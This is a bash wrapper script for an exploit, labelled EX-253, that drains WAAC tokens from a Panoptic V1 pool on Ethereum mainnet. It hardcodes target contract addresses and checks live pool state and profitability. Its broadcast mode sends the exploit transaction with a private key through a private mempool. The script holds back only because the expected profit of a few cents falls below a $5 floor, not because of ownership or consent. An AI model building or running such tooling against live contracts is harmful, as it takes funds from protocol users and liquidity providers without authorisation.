#!/usr/bin/env bash
# EX-253 Panoptic V1 WAAC exploit — guarded wrapper.
# VERDICT: NO-GO (no_go). Expected net now is ~$0.03 (flash route) or ~-$0.00 (buy/sell cycle),
# far below the $5 floor; max realizable net for a pre-existing WAAC holder is ~\$0.42.
# Default mode is --dry-run (read-only preflight + fork verification). No secrets in this file.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
RPC_URL_EFF="${RPC_URL:-${ETH_RPC_URL:-}}"
if [ -z "$RPC_URL_EFF" ]; then
  echo "ABORT: export RPC_URL to an Ethereum mainnet RPC (archive/standard); never put key-bearing URLs in files." >&2
  exit 1
fi

POOL=0x0000000000007ee9f95090e9Dc21E3D61B6997b2
CT0=0x49d49dfaE00984a54B02f2EC54C83866bF3DB55C
CT1=0xdFdecC4948F19a3062Ef260d76F9EfE3d21aa7E4
WAAC=0x30aE41D5f9988D359c733232C6c693c0e645C77E
UNI=0xebA623e4F5c7735427a9EF491ecEE082DD4bF6CE
POOL_IMPL=0x0000000000001B1A7fe31692d107cAA42fb06862
POOL_IMPL_HASH=0x21a2947cacc7eacd3b3da27df03ed97b3a7a69c0a8cfc1f8c2561285a9ab1078
CT_IMPL=0x000000000001931ac40ff8b16F08E47D2A7CD650
CT_IMPL_HASH=0xfbbb7521cf37a0985eea0b8f91dae78f33dbc444e3bd8c1d52551e4fe4cb4550
PIN_BLOCK="${PIN_BLOCK:-26739804}"

preflight() {
  echo "== EX-253 Panoptic V1 preflight (read-only) =="
  local chain head hash
  chain=$(cast chain-id --rpc-url "$RPC_URL_EFF")
  if [ "$chain" != "1" ]; then echo "ABORT: chain id $chain != 1" >&2; exit 1; fi
  head=$(cast block-number --rpc-url "$RPC_URL_EFF")
  echo "chain_id=1 head_block=$head"
  hash=$(cast keccak "$(cast code "$POOL_IMPL" --rpc-url "$RPC_URL_EFF")")
  if [ "$hash" != "$POOL_IMPL_HASH" ]; then echo "ABORT: PanopticPool impl codehash changed: $hash" >&2; exit 1; fi
  hash=$(cast keccak "$(cast code "$CT_IMPL" --rpc-url "$RPC_URL_EFF")")
  if [ "$hash" != "$CT_IMPL_HASH" ]; then echo "ABORT: CollateralTracker impl codehash changed: $hash" >&2; exit 1; fi
  echo "impl codehashes OK"
  local pa wpool wuni basefee
  pa=$(cast call "$CT0" "getPoolData()(uint256,uint256,uint256)" --rpc-url "$RPC_URL_EFF" | head -1)
  wpool=$(cast call "$WAAC" "balanceOf(address)(uint256)" "$POOL" --rpc-url "$RPC_URL_EFF" | head -1 | awk '{print $1}')
  wuni=$(cast call "$WAAC" "balanceOf(address)(uint256)" "$UNI" --rpc-url "$RPC_URL_EFF" | head -1 | awk '{print $1}')
  basefee=$(cast block "$head" --field baseFeePerGas --rpc-url "$RPC_URL_EFF")
  echo "CT0.s_poolAssets=$pa pool_waac_balance=$wpool unipool_waac_balance=$wuni basefee_wei=$basefee"
  if [ "$pa" != "2" ]; then echo "ABORT: pool s_poolAssets changed (expected 2; already drained/state changed)" >&2; exit 1; fi
  if [ "$wpool" -lt 4 ]; then echo "ABORT: pool WAAC balance < 4 (expected 4, tracked 2 + untracked 2)" >&2; exit 1; fi
  echo 'Economics: gross cycle ~+0.000198 WETH (~$0.30); gas ~3.5-3.9M * basefee; expected net now ~$0.03 (Aave WETH flash) / ~-$0.00 (buy-sell cycle); max ~$0.42 for pre-existing WAAC holder. NO-GO (<$5).' 
}

case "$MODE" in
  --dry-run|dry-run)
    preflight
    echo "[dry-run] Fork verification at block $PIN_BLOCK (no broadcast); output/cache in /tmp."
    OUTD="/tmp/ex253_broadcast_out"; CACHD="/tmp/ex253_broadcast_cache"
    if [ "$PIN_BLOCK" = "latest" ] || [ "$PIN_BLOCK" = "live" ]; then
      FOUNDRY_OUT="$OUTD" FOUNDRY_CACHE_PATH="$CACHD" forge test --fork-url "$RPC_URL_EFF" --match-path test/PanopticFork.t.sol --match-test test_buy_exploit_sell_cycle -vv
    else
      FOUNDRY_OUT="$OUTD" FOUNDRY_CACHE_PATH="$CACHD" forge test --fork-url "$RPC_URL_EFF" --fork-block-number "$PIN_BLOCK" --match-path test/PanopticFork.t.sol --match-test test_buy_exploit_sell_cycle -vv
    fi
    echo 'DRY-RUN COMPLETE. EX-253 is NO-GO (expected net < $5); do NOT broadcast without CONFIRM_NO_GO_OVERRIDE=YES.' 
    ;;
  --broadcast|broadcast)
    if [ "${CONFIRM_BROADCAST:-NO}" != "YES" ]; then echo "ABORT: set CONFIRM_BROADCAST=YES to broadcast" >&2; exit 1; fi
    if [ "${CONFIRM_NO_GO_OVERRIDE:-NO}" != "YES" ]; then echo 'ABORT: EX-253 is NO-GO (< $5 net); set CONFIRM_NO_GO_OVERRIDE=YES only for research reproduction' >&2; exit 1; fi
    if [ -z "${PRIVATE_KEY:-}" ]; then echo "ABORT: PRIVATE_KEY env required (never pass key on command line)" >&2; exit 1; fi
    preflight
    SUBMIT_RPC_URL="${PRIVATE_RPC_URL:-REDACTED}"
    echo "Broadcast route (private mempool recommended): $SUBMIT_RPC_URL"
    read -r -p "Type BROADCAST to continue: " ok
    [ "$ok" = "BROADCAST" ] || { echo "aborted"; exit 1; }
    export RPC_URL="$RPC_URL_EFF"
    FOUNDRY_OUT="/tmp/ex253_broadcast_out" FOUNDRY_CACHE_PATH="/tmp/ex253_broadcast_cache" \
      forge script src/PanopticWAACExploit.s.sol:PanopticWAACExploit --rpc-url "$SUBMIT_RPC_URL" --broadcast -vvvv
    ;;
  *)
    echo "usage: $0 [--dry-run|--broadcast] (env: RPC_URL; broadcast: PRIVATE_KEY, CONFIRM_BROADCAST=YES, CONFIRM_NO_GO_OVERRIDE=YES, optional PRIVATE_RPC_URL, BUY_WAAC=0|1, WRAP_ETH, UNWRAP_ETH)" >&2
    exit 2
    ;;
esac
